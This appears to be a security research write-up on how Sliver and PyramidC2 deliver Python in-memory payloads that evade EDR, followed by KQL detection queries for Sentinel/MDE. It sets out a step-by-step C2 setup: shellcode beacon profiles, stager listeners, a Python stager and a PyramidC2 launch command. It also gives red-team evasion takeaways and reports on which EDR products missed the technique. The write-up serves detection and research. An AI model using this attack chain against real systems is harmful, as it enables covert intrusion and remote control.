# 🛡️ Detecting EDR Bypass with Trusted Open Source Tools
## _How Sliver and PyramidC2 Enable In-Memory Attacks (and How to Hunt Them)_

<div align="center">

**A World-Class Defender's Guide to Recognizing Python In-Memory Payload Delivery and Process Injection in the Age of Open-Source C2 Frameworks**

**Authors:** Mike Gibbs, K.J  
**Target Audience:** Elite Red Teams, Blue Teams & Security Researchers  
**Classification:** Advanced Technical Research  

![Version](https://img.shields.io/badge/Version-1.0-blue.svg)
![Research](https://img.shields.io/badge/Research-Active-green.svg)
![Audience](https://img.shields.io/badge/Audience-Everyone-red.svg)

</div>

---

## 🎯 Executive Summary

This research presents a comprehensive analysis of how modern adversaries leverage **Sliver C2** and **PyramidC2** frameworks to execute sophisticated EDR/XDR bypass techniques through trusted Python interpreters. Our controlled laboratory analysis demonstrates:

- ⚡ **Effective EDR bypass techniques** using in-memory payload delivery
- 🔍 **Advanced detection methodologies** with proven KQL hunting queries  
- 🧪 **Multi-EDR testing** across CrowdStrike Falcon, Rapid7, and Microsoft Defender
- 📊 **Real-world telemetry** from actual engagements


## 🎓 Technical Introduction

> 🔬 **Research Methodology:** This analysis combines offensive security techniques with defensive countermeasures, providing both red and blue teams with actionable intelligence. All testing was conducted in controlled environments with proper authorization.

Modern adversaries increasingly leverage **trusted binaries** and **Living off the Land** (LotL) techniques to evade detection. This research explores how Python—a legitimate, widely-deployed interpreter—can be weaponized for:

- **In-memory payload execution** without disk artifacts
- **Process injection** into trusted Windows processes  
- **C2 communication** over legitimate HTTPS channels
- **EDR evasion** through trusted execution contexts



### Threat Intelligence Context

**MITRE ATT&CK Mapping:**
- **T1055**: Process Injection
- **T1027**: Obfuscated Files or Information  
- **T1071.001**: Application Layer Protocol (HTTPS)
- **T1059.006**: Command and Scripting Interpreter (Python)
- **T1620**: Reflective Code Loading

> 🔎 This analysis provides a comprehensive DFIR-focused walkthrough showing how adversaries leverage **Sliver C2** and **PyramidC2** to bypass EDR/XDR using trusted, in-memory techniques. You'll see both attacker workflow **and** blue team detection queries (**KQL**) proven to catch these behaviors in enterprise environments.  
> _All sensitive values are redacted. Official documentation is linked throughout._

---

## 📋 Table of Contents

- 🎯 [Executive Summary](#-executive-summary)
- 🎓 [Technical Introduction](#-technical-introduction)
- ⚙️ [Attack Workflow & Lab Setup](#️-attack-workflow--lab-setup)
- 🚀 [Step-by-Step: In-Memory Payload Delivery](#-step-by-step-in-memory-payload-delivery)
- 🛡️ [Detection and Defensive Analysis](#️-detection-and-defensive-analysis)
- 🔬 [KQL Detection Queries for Sentinel/MDE](#-kql-detection-queries-for-sentinelmde)
-  [Defensive Recommendations](#-defensive-recommendations)
- 🔗 [References](#-references)

---





## 🚀 Step-by-Step: In-Memory Payload Delivery

### Prerequisites and Dependencies

**Required Tools:**
- Sliver Framework (latest release)
- PyramidC2 (GitHub: naksyn/Pyramid)
- Python 3.11+ (critical for compatibility)
- OpenSSL for certificate generation

**Network Requirements:**
- Internet-accessible command server
- Valid SSL certificate 

---

### Step 1:  Sliver Server Configuration

```bash
# Generate profile with enhanced evasion
profiles new beacon \
  --http https://<domain>:443 \
  --format shellcode \
  --arch amd64 \
  --os windows \
```

**Key Parameters:**
- `--http https://<domain>:443`: C2 callback over HTTPS with certificate pinning
- `--format shellcode`: Position-independent shellcode for injection


📖 **Reference:** [Sliver Documentation - Profiles](https://sliver.sh/docs?name=Profiles)

---

### Step 2: Configure Multi-Stage Listeners

```bash
# HTTP stager listener (initial contact)
stage-listener \
  --url http://<domain>:80 \
  --profile win64 

# HTTPS C2 listener (persistent communication)
https --lport 443 --lhost 0.0.0.0 

```

📖 **Reference:** [Sliver Documentation - Listeners](https://sliver.sh/docs?name=HTTP%28S%29%20C2)

---

### Step 3: Generate Optimized Python Stager

```bash
# Generate stager with advanced options
generate stager \
  --format python \
  --lhost <domain> \
  --lport 80 \
  --arch amd64 \
  --protocol http \

```


---

### Step 4: PyramidC2 Configuration

```bash
# Clone and configure Pyramid
git clone https://github.com/naksyn/Pyramid.git
cd Pyramid

# Install dependencies with specific versions
pip3.11 install -r requirements.txt --upgrade

# Edit shellcode module
vim Server/Modules/shellcode.py
# Insert optimized shellcode from Step 4
```

**PyramidC2 Directory Structure:**
```
Pyramid/
├── Server/
│   ├── pyramid.py              # Main server
│   ├── Modules/
│   │   ├── shellcode.py        # Payload module
│   │   └── crypto.py           # Encryption handler
│   └── certs/                  # SSL certificates
└── Client/
    └── templates/              # Client templates
```

### Step 5: SSL Certificate Generation

```bash
# Generate certificates
openssl req -x509 -newkey rsa:4096 -keyout certs/server.key -out certs/server.crt -days 365 -nodes
```

---

### Step 6: Python 3.11 Installation

```bash
# Install Python 3.11
sudo apt update
sudo apt install python3.11
python3.11 --version
```

---

### Step 8: Launch PyramidC2

```bash
# Production deployment command
python3.11 pyramid.py \
-p 443 -ssl -u testuser \
-pass Sup3rP4ss! \
-enc "chacha20" \
-passenc "TestPass1" \
-server "<domain>" \
-generate \
-setcradle shellcode.py
```


📖 **Reference:** [PyramidC2 Usage Guide](https://github.com/naksyn/Pyramid#usage)

---

### 📋 Complete Attack Chain Summary

| Phase | Tool | Purpose | Key Command |
|-------|------|---------|-------------|
| **1. Profile Creation** | Sliver | Generate beacon profile | `profiles new beacon` |
| **2. Listener Setup** | Sliver | Stage and C2 listeners | `stage-listener --url http://<domain>:80` |
| **3. Stager Generation** | Sliver | Python-format payload | `generate stager --format python` |
| **4. Shellcode Integration** | PyramidC2 | Insert shellcode | `vim Server/Modules/shellcode.py` |
| **5. Loader Config** | PyramidC2 | Prepare Python loader | `pip3.11 install -r requirements.txt` |
| **6. SSL Setup** | OpenSSL | Generate certificates | `openssl req -x509 -newkey rsa:4096` |
| **7. Python Install** | System | Install runtime | `sudo apt install python3.11` |
| **8. C2 Launch** | PyramidC2 | Operational server | `python3.11 pyramid.py -p 443 -ssl` |



## 🛡️ Detection and Defensive Analysis

### Sliver Default Behavior Analysis

> 💡 **Critical Finding:** Sliver's default configuration uses `notepad.exe` as the injection target for post-exploitation activities, creating a high-fidelity detection opportunity.

**Evidence from Sliver Source Code:**
The following code snippet from `sliver/client/command/exec/commands.go` demonstrates the hardcoded injection target:



📖 **Source Reference:** [BishopFox/sliver - commands.go Line 57](https://github.com/BishopFox/sliver/blob/master/client/command/exec/commands.go#L57)

**Defensive Implications:**
- **High-Fidelity IOC:** Any python.exe spawning notepad.exe warrants investigation
- **Process Genealogy:** Monitor parent-child relationships for anomalies
- **Memory Analysis:** Injection into notepad.exe from non-standard parents

### Evidence Collection Screenshots

#### Sliver C2 Operator Panel & Process Context
![Sliver C2 Interface](https://github.com/user-attachments/assets/db5d40a4-77e3-4623-9083-9d8d22937bfa)

*Figure 1: Sliver command.go source code showing notepad.exe injection target*

![Process Tree](https://github.com/user-attachments/assets/37a00bce-3873-4283-805b-21ea7c392a7d)

*Figure 2: Process execution flow and command structure*

![Memory Injection](https://github.com/user-attachments/assets/86f047ac-07ba-4573-ae81-cc7881166637)

*Figure 3: Memory injection evidence shown in Sentinel*

### Notepad.exe CLR Module Loading (Rubeus Detection)

**Key Observations:**
- Python process executes from user directory (`C:\Users\<user>\AppData\Local\`)
- Notepad.exe loaded as CLR module indicates .NET assembly injection
- Process injection occurs via `CreateRemoteThread` API

![CLR Module Loading](https://github.com/user-attachments/assets/ad3a09e3-187f-422a-858b-6fdb3619abde)

*Figure 4: Notepad.exe loading as CLR module - Rubeus detection*

**Defensive Analysis:**
- **Anomaly:** Python rarely requires notepad.exe for legitimate operations
- **Context:** User-path Python execution vs. system-path execution
- **Timing:** Correlation between Python execution and notepad.exe spawn

### Multi-EDR Environment Testing

#### Environment 1: CrowdStrike Falcon + Rapid7
![Falcon Environment](https://github.com/user-attachments/assets/4c77f9e9-d122-48f7-8071-5524fda56831)

*Figure 5: CrowdStrike Falcon sensor status*

**Results:** Complete bypass - no alerts generated
**Analysis:** Signature-based detection failed to identify in-memory techniques

#### Environment 2: CrowdStrike Falcon Only
![Rapid7 Environment](https://github.com/user-attachments/assets/58d2c5ea-cf3d-4927-ad59-4b5c88eff03f)

*Figure 6: Combined Falcon and Rapid7 deployment*

**Results:** Partial detection - network anomalies flagged
**Analysis:** Behavioral analysis detected unusual network patterns

### PyramidC2 Obfuscation Techniques

![PyramidC2 Loader](https://github.com/user-attachments/assets/8f2dda6d-a5cd-4f5f-a270-f69bb2a429e2)

*Figure 7: PyramidC2 Python loader with compression and obfuscation*

**Technical Analysis:**
- **Compression:** zlib compression reduces payload size by ~40%
- **Encoding:** Base64 encoding evades simple string matching
- **Encryption:** ChaCha20 provides forward secrecy
- **Memory-Only:** No disk artifacts during execution

### AMSI Bypass Attempts

![AMSI Patch Detection](https://github.com/user-attachments/assets/279bb797-ae78-4dfc-95ff-4da9f881e467)

*Figure 8: Microsoft Defender flagging AMSI patch attempts*

**Critical Insight:** Microsoft Defender for Endpoint successfully detected `AMSI_Patch_T` behavior, indicating:
- **Behavioral Detection Works:** Memory patching attempts are monitored
- **Evasion Limitation:** AMSI bypass techniques are increasingly detected
- **Recommendation:** Focus on pre-AMSI evasion rather than patch-based bypasses

---

## 🔬 KQL Detection Queries for Sentinel/MDE

> Use these in Microsoft Sentinel (all MDE/AMA connectors enabled).  
> **Tune for your environment: allow-list known good paths or processes as needed.**

### 1. Detect Process Injection APIs via Python (Sliver/Pyramid)

```kusto
DeviceEvents
| where TimeGenerated >= ago(7d)
| where ActionType in ("WriteProcessMemoryApiCall", "CreateRemoteThreadApiCall", "QueueUserApcRemoteApiCall")
| where InitiatingProcessFileName == "python.exe"
| project TimeGenerated, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, FileName, ActionType, ProcessId, InitiatingProcessAccountName
| order by TimeGenerated desc
```

### 2. Detect Python Spawning Notepad/Suspicious Processes

```kusto
DeviceProcessEvents
| where TimeGenerated >= ago(7d)
| where InitiatingProcessFileName == "python.exe"
| where FileName in~("notepad.exe", "dllhost.exe", "svchost.exe")
| project TimeGenerated, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine, FileName, ProcessCommandLine, ProcessId, AccountName
| order by TimeGenerated desc
```

### 3. Detect Python Outbound Network Connections (Likely C2)

```kusto
DeviceNetworkEvents
| where Timestamp >= ago(7d)
| where InitiatingProcessFileName == "python.exe"
| where ipv4_is_private(RemoteIP) == false
| project TimeGenerated, DeviceName, InitiatingProcessCommandLine, RemoteIP, RemoteUrl, RemotePort, Protocol, InitiatingProcessAccountName
| order by TimeGenerated desc
```

---

##  Defensive Recommendations

### Immediate Actions (0-24 hours)

1. **Deploy Enhanced KQL Rules**
   ```kusto
   // Emergency detection rule for Python injection
   DeviceEvents
   | where ActionType in ("CreateRemoteThreadApiCall", "WriteProcessMemoryApiCall")
   | where InitiatingProcessFileName =~ "python.exe"
   | where FileName !in~ ("python.exe", "pythonw.exe")
   ```

2. **Enable Process Monitoring**
   - Configure Sysmon with detailed process creation logging
   - Enable Windows ETW for API call monitoring

3. **Network Segmentation**
   - Block Python.exe outbound internet access where not required
   - Implement DNS monitoring for Python processes
   - Configure proxy logs for Python traffic analysis

### Long-term Strategic Improvements (1-12 months)

1. **Zero Trust Architecture**
   - Implement device attestation and compliance checking
   - Deploy continuous device health monitoring
   - Enforce least-privilege access models

2. **Advanced Analytics**
   - Machine learning models for behavioral analysis
   - User and Entity Behavior Analytics (UEBA)
   - Threat hunting automation with SOAR platforms

3. **Red Team Exercises**
   - Regular purple team exercises using these techniques
   - Tabletop exercises for incident response
   - Continuous validation of detection capabilities


## 🔗 References

### Primary Sources
- 📖 [Sliver Framework Documentation](https://sliver.sh/docs/)
- 🧬 [PyramidC2 Official Repository](https://github.com/naksyn/Pyramid)
- 🐍 [Python 3.11 Official Documentation](https://docs.python.org/3.11/)
- 🔐 [OpenSSL Documentation](https://www.openssl.org/docs/)

### Research Papers & Articles
- 🕵️‍♂️ [Living Off the Blind Spot - EDR Evasion Research](https://www.naksyn.com/edr%20evasion/2022/09/01/operating-into-EDRs-blindspot.html)
- 📊 [MITRE ATT&CK Framework](https://attack.mitre.org/)
- 🛡️ [Microsoft Defender ATP Documentation](https://docs.microsoft.com/en-us/microsoft-365/security/defender-endpoint/)
- 🔍 [Microsoft Sentinel KQL Reference](https://docs.microsoft.com/en-us/azure/sentinel/kusto-overview)

### Technical References
- 🔧 [Sysmon Configuration Guide](https://github.com/SwiftOnSecurity/sysmon-config)
- 📡 [Sigma Detection Rules](https://github.com/SigmaHQ/sigma)
- 🎯 [YARA Rules Repository](https://github.com/Yara-Rules/rules)
- 🧪 [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team)

### Source Code Analysis
- 💻 [Sliver Client Command Implementation](https://github.com/BishopFox/sliver/blob/master/client/command/exec/commands.go)
- 🔬 [PyramidC2 Core Modules](https://github.com/naksyn/Pyramid/tree/main/Server/Modules)
- 🛠️ [Windows API Reference](https://docs.microsoft.com/en-us/windows/win32/api/)

---

## 📝 Conclusion

> **This comprehensive analysis demonstrates how trusted interpreters can be weaponized for sophisticated EDR bypass techniques while providing enterprise security teams with actionable detection and mitigation strategies.**

**Key Takeaways for Red Teams:**
- Leverage trusted binaries for enhanced evasion
- Combine multiple C2 frameworks for resilience
- Focus on in-memory techniques to avoid disk artifacts

**Key Takeaways for Blue Teams:**
- Behavioral analysis outperforms signature-based detection
- Multi-layered monitoring provides better coverage
- Continuous threat hunting is essential for advanced attacks

**Key Takeaways for Security Researchers:**
- Open-source C2 frameworks are rapidly evolving
- Detection engineering requires constant adaptation
- Cross-platform techniques are becoming more prevalent

⚠️ **Legal Notice:** *This research is intended for authorized security testing and educational purposes only. Always operate within proper legal boundaries and with explicit permission. Unauthorized use of these techniques may violate local, state, and federal laws.*

---

</div>